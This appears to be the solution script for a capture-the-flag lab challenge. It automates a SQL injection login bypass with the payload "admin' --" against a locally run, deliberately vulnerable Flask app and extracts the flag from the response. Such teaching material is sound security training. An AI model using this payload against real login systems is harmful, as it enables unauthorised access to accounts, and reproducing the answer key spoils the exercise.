"""
solve.py
--------
Solution script for Challenge 3: automates the SQL injection login
bypass against the vulnerable Flask app.

Make sure the target app is running first:
    cd ../challenge
    python3 init_db.py
    python3 app.py

Then, in another terminal:
    python3 solve.py
"""

import re

import requests

TARGET_URL = "http://127.0.0.1:5000/"

# Classic SQL injection payload: closes the username string early and
# comments out the rest of the query (including the password check).
PAYLOAD_USERNAME = "admin' --"
PAYLOAD_PASSWORD = "anything"


if __name__ == "__main__":
    print(f"[*] Sending SQL injection payload to {TARGET_URL}")
    print(f"    username = {PAYLOAD_USERNAME!r}")
    print(f"    password = {PAYLOAD_PASSWORD!r}")

    response = requests.post(
        TARGET_URL,
        data={"username": PAYLOAD_USERNAME, "password": PAYLOAD_PASSWORD},
        timeout=5,
    )

    match = re.search(r"FLAG\{[^}]+\}", response.text)
    if match:
        print(f"[+] Login bypassed! Flag: {match.group(0)}")
    else:
        print("[-] Payload did not work. Is the server running? Check app.py.")
